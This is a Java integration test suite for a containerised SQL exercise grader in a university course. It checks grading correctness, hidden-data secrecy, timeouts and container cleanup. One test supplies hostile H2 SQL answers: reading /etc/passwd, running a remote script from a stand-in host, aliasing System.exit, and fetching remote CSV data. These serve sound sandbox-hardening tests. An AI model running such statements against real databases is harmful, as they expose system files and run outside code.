package ar.edu.utn.frc.tup.p4.agent.run;

import ar.edu.utn.frc.tup.p4.sql.domain.SqlAnswerKey;
import ar.edu.utn.frc.tup.p4.sql.domain.SqlDataset;
import ar.edu.utn.frc.tup.p4.sql.domain.SqlKeyParser;
import ar.edu.utn.frc.tup.p4.sql.domain.SqlKind;
import ar.edu.utn.frc.tup.p4.sqlcontract.*;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.ArrayList;
import java.util.List;
import java.util.Map;
import java.util.UUID;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.condition.EnabledIfSystemProperty;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.ValueSource;
import org.yaml.snakeyaml.LoaderOptions;
import org.yaml.snakeyaml.Yaml;
import org.yaml.snakeyaml.constructor.SafeConstructor;
import static org.assertj.core.api.Assertions.assertThat;

/** Actual isolated SQL using production supervision; no SQL is executed on the test host. */
@EnabledIfSystemProperty(named = "sandbox.sql.integration", matches = "true")
class SqlContainerIntegrationTest {
    private static SqlAnswerKey fixture(String name) throws Exception {
        Path root = Path.of("").toAbsolutePath();
        while (root != null && !Files.isDirectory(root.resolve("test-fixtures/sql"))) {
            root = root.getParent();
        }
        assertThat(root).isNotNull();
        try (var stream = Files.newInputStream(root.resolve("test-fixtures/sql/" + name + "/tests/answer-key.yml"))) {
            Map<?, ?> yaml = new Yaml(new SafeConstructor(new LoaderOptions())).load(stream);
            List<String> problems = new ArrayList<>();
            SqlAnswerKey key = SqlKeyParser.parse(yaml, problems);
            assertThat(problems).isEmpty();
            return key;
        }
    }

    static SqlOperationInput input(SqlOperation operation, SqlAnswerKey key, String answer) {
        var material = SqlJson.MAPPER.valueToTree(key);
        return new SqlOperationInput(1, UUID.randomUUID(), operation, SqlJson.digest(material.toString()),
                SqlJson.digest(answer == null ? "catalog" : answer), "sql-image-fixture", SqlOperationInput.ENGINE_VERSION,
                material, answer, new SqlExecutionLimits(3000, 6000, 10_000, 1000, 20_000, 1000));
    }

    static SqlOperationResult execute(SqlOperationInput input) throws Exception {
        try (DockerEngine engine = DockerClients.connect()) {
            String image = engine.control().inspectImageCmd(System.getProperty("sandbox.sql.image", "sandbox-sql-h2:local")).exec().getId();
            ContainerRunner local = new ContainerRunner() {
                @Override
                public RunnerRun run(RunnerJob job, byte[] tests) throws RunException {
                    throw new RunException("this integration fixture only runs supervised work");
                }

                @Override
                public RunnerRun runSupervised(SupervisedJob job, byte[] stdin) throws RunException {
                    RunnerRun run = new RunnerContainer(engine, System.err).executeSupervised(
                            new SupervisedJob(image, job.limits(), job.hint()), stdin);
                    String nonce = new String(stdin, 0, 32, StandardCharsets.US_ASCII);
                    SupervisedReport report = SupervisedReport.parse(run.evidence().stdout(), nonce, "sql-result.json");
                    report.evidence().stderr().lines().filter(line -> line.contains("sql phase="))
                            .forEach(System.out::println);
                    assertThat(report.evidence().stdout() + report.evidence().stderr()).doesNotContain("do-not-leak");
                    return run;
                }
            };
            SqlOperationResult result = new SqlContainerExecutor(local).execute(input, image);
            assertThat(engine.control().listContainersCmd().withShowAll(true)
                    .withLabelFilter(Map.of("sandbox.job", "sql-" + input.operationId())).exec()).isEmpty();
            return result;
        }
    }

    @ParameterizedTest
    @ValueSource(strings = {"query-join", "dml-update", "ddl-create-table"})
    void executesExistingExercisesAndPublicCatalogInFreshContainers(String name) throws Exception {
        SqlAnswerKey key = fixture(name);
        assertThat(execute(input(SqlOperation.CERTIFY, key, null)).status()).isEqualTo(SqlOperationResult.Status.COMPLETED);
        var result = execute(input(SqlOperation.GRADE, key, key.reference()));
        assertThat(result.status()).isEqualTo(SqlOperationResult.Status.COMPLETED);
        assertThat(result.body().path("items")).hasSize(key.datasets().size());
        result.body().path("items").forEach(item -> assertThat(item.path("correct").asBoolean()).isTrue());
        SqlAnswerKey visible = new SqlAnswerKey(key.kind(), key.schema(), List.of(key.visibleDataset()), null, key.verifyQuery(), key.compare());
        assertThat(execute(input(SqlOperation.PREVIEW, visible, null)).body().path("tables").isArray()).isTrue();
        assertThat(execute(input(SqlOperation.PREVIEW, visible, key.reference())).body().path("run").path("status").asText()).isEqualTo("OK");
    }

    @Test
    void incorrectAnswersCannotExposeHiddenExpectedRows() throws Exception {
        SqlAnswerKey key = new SqlAnswerKey(SqlKind.QUERY, "CREATE TABLE t(id INT, label VARCHAR(50))",
                List.of(new SqlDataset("visible", "INSERT INTO t VALUES(1,'public')"),
                        new SqlDataset("private", "INSERT INTO t VALUES(2,'do-not-leak')")),
                "SELECT label FROM t", null, null);
        var result = execute(input(SqlOperation.GRADE, key, "SELECT 'wrong' AS label"));
        assertThat(result.status()).isEqualTo(SqlOperationResult.Status.COMPLETED);
        assertThat(result.body().toString()).contains("public").doesNotContain("do-not-leak");
        assertThat(result.body().path("items").get(1).path("feedback").hasNonNull("expected")).isFalse();
    }

    @Test
    void invalidReferenceCannotBecomeAStudentZero() throws Exception {
        SqlAnswerKey key = fixture("query-join");
        SqlAnswerKey invalid = new SqlAnswerKey(key.kind(), key.schema(), key.datasets(),
                "SELECT * FROM invalid_teacher_table", key.verifyQuery(), key.compare());
        var result = execute(input(SqlOperation.GRADE, invalid, "SELECT 1"));
        assertThat(result.status()).isEqualTo(SqlOperationResult.Status.REFERENCE_INVALID);
        assertThat(result.body().path("items").isNull()).isTrue();
    }

    @ParameterizedTest
    @ValueSource(strings = {"CALL FILE_READ('/etc/passwd')", "SELECT FILE_READ('/etc/passwd')",
            "RUNSCRIPT FROM 'http://example.invalid/attack.sql'", "CREATE ALIAS evil FOR 'java.lang.System.exit'",
            "SELECT CSVREAD('http://example.invalid/data.csv')"})
    void hostileAnswersCannotAccessFilesNetworkOrJava(String script) throws Exception {
        var result = execute(input(SqlOperation.GRADE, fixture("query-join"), script));
        assertThat(result.status()).isEqualTo(SqlOperationResult.Status.COMPLETED);
        result.body().path("items").forEach(item -> assertThat(item.path("correct").asBoolean()).isFalse());
        assertThat(result.body().toString()).doesNotContain("root:x:", "java.lang.System.exit");
    }
    @Test
    void preservesNullsDuplicatesEmptyResultsAndDecimalTolerance() throws Exception {
        SqlAnswerKey key = new SqlAnswerKey(SqlKind.QUERY, "CREATE TABLE t(id INT, amount DECIMAL(10,3), label VARCHAR(50))",
                List.of(new SqlDataset("visible", "INSERT INTO t VALUES(1,1.000,NULL),(1,1.000,NULL),(2,2.000,'\u00f1')")),
                "SELECT id,amount,label FROM t", null,
                new ar.edu.utn.frc.tup.p4.sql.domain.SqlCompareSpec(false, ar.edu.utn.frc.tup.p4.sql.domain.SqlCompareSpec.ColumnNames.MATCH, new java.math.BigDecimal("0.01")));
        var good = execute(input(SqlOperation.GRADE, key, "SELECT id,amount+0.001 AS amount,label FROM t ORDER BY id DESC"));
        assertThat(good.body().path("items").get(0).path("correct").asBoolean()).isTrue();
        for (String wrong : List.of("SELECT DISTINCT id,amount,label FROM t", "SELECT id,amount,label FROM t WHERE 1=0",
                "SELECT id,amount AS wrong_name,label FROM t", "SELECT id,amount,COALESCE(label,'') AS label FROM t")) {
            assertThat(execute(input(SqlOperation.GRADE, key, wrong)).body().path("items").get(0).path("correct").asBoolean()).isFalse();
        }
    }

    @Test
    void expensiveStudentQueryTimesOutWithoutContaminatingTheNextWork() throws Exception {
        String values = java.util.stream.IntStream.range(0, 300).mapToObj(n -> "(" + n + ")")
                .collect(java.util.stream.Collectors.joining(","));
        SqlAnswerKey key = new SqlAnswerKey(SqlKind.QUERY, "CREATE TABLE t(id INT)",
                List.of(new SqlDataset("visible", "INSERT INTO t VALUES" + values)), "SELECT COUNT(*) AS total FROM t", null, null);
        var original = input(SqlOperation.GRADE, key,
                "SELECT SUM(a.id+b.id+c.id+d.id) AS total FROM t a CROSS JOIN t b CROSS JOIN t c CROSS JOIN t d");
        var limited = new SqlOperationInput(1, original.operationId(), original.operation(), original.exerciseSnapshot(),
                original.responseSnapshot(), original.contextId(), original.engineVersion(), original.material(), original.answer(),
                new SqlExecutionLimits(500, 3000, 6000, 1000, 20_000, 1000));
        var result = execute(limited);
        assertThat(result.status()).isEqualTo(SqlOperationResult.Status.COMPLETED);
        assertThat(result.body().path("items").get(0).path("correct").asBoolean()).isFalse();
        assertThat(result.body().toString().toLowerCase(java.util.Locale.ROOT)).contains("time");
        assertThat(execute(input(SqlOperation.GRADE, key, key.reference())).body().path("items").get(0).path("correct").asBoolean()).isTrue();
    }

    @Test
    void excessiveVisibleOutputIsExplicitlyTruncatedAndOfficialComparisonCannotPassIt() throws Exception {
        SqlAnswerKey key = new SqlAnswerKey(SqlKind.QUERY, "CREATE TABLE t(id INT)",
                List.of(new SqlDataset("visible", "INSERT INTO t VALUES(1),(2),(3)")), "SELECT id FROM t", null, null);
        var trial = input(SqlOperation.PREVIEW, new SqlAnswerKey(key.kind(), key.schema(), key.datasets(), null, null, null), key.reference());
        var tiny = new SqlOperationInput(1, trial.operationId(), trial.operation(), trial.exerciseSnapshot(), trial.responseSnapshot(),
                trial.contextId(), trial.engineVersion(), trial.material(), trial.answer(), new SqlExecutionLimits(3000, 6000, 10_000, 1, 10, 100));
        var result = execute(tiny);
        assertThat(result.body().path("run").path("truncated").asBoolean()).isTrue();
        assertThat(result.body().path("run").path("rows")).hasSize(1);
        var official = new SqlOperationInput(1, UUID.randomUUID(), SqlOperation.GRADE, tiny.exerciseSnapshot(), tiny.responseSnapshot(),
                tiny.contextId(), tiny.engineVersion(), SqlJson.MAPPER.valueToTree(key), key.reference(), tiny.limits());
        assertThat(execute(official).status()).isEqualTo(SqlOperationResult.Status.REFERENCE_INVALID);
    }    @Test
    void durableCancellationRemovesTheRealContainerBeforeReturning() throws Exception {
        var request = input(SqlOperation.GRADE, fixture("query-join"), "SELECT 1");
        java.util.concurrent.atomic.AtomicReference<Throwable> outcome = new java.util.concurrent.atomic.AtomicReference<>();
        Thread thread = Thread.ofPlatform().start(() -> {
            try {
                execute(request);
            } catch (Throwable stopped) {
                outcome.set(stopped);
            }
        });
        try (DockerEngine engine = DockerClients.connect()) {
            long until = System.nanoTime() + java.time.Duration.ofSeconds(20).toNanos();
            boolean observed = false;
            while (thread.isAlive() && System.nanoTime() < until) {
                if (!engine.control().listContainersCmd().withShowAll(true)
                        .withLabelFilter(Map.of(RunnerSpec.JOB_LABEL, "sql-" + request.operationId())).exec().isEmpty()) {
                    observed = true;
                    break;
                }
                Thread.sleep(10);
            }
            assertThat(observed).isTrue();
            SqlContainerExecutor.cancel(engine, request.operationId());
            thread.interrupt();
            thread.join(java.time.Duration.ofSeconds(20));
            assertThat(thread.isAlive()).isFalse();
            assertThat(outcome.get()).isNotNull();
            assertThat(engine.control().listContainersCmd().withShowAll(true)
                    .withLabelFilter(Map.of(RunnerSpec.JOB_LABEL, "sql-" + request.operationId())).exec()).isEmpty();
        } finally {
            thread.interrupt();
            thread.join(java.time.Duration.ofSeconds(20));
        }
    }    @Test
    void invalidTeacherSetupIsNeverReportedAsAStudentMistake() throws Exception {
        SqlAnswerKey key = new SqlAnswerKey(SqlKind.QUERY, "CREATE TABLE t(id INT)",
                List.of(new SqlDataset("visible", "INSERT INTO missing_teacher_table VALUES(1)")),
                "SELECT id FROM t", null, null);
        var invalid = execute(input(SqlOperation.GRADE, key, "SELECT 1"));
        assertThat(invalid.status()).isEqualTo(SqlOperationResult.Status.REFERENCE_INVALID);
        assertThat(invalid.body().hasNonNull("items")).isFalse();
        SqlAnswerKey visible = new SqlAnswerKey(key.kind(), key.schema(), key.datasets(), null, null, null);
        var preview = execute(input(SqlOperation.PREVIEW, visible, "SELECT id FROM t"));
        assertThat(preview.status()).isEqualTo(SqlOperationResult.Status.REFERENCE_INVALID);
        assertThat(preview.body().hasNonNull("run")).isFalse();
    }}
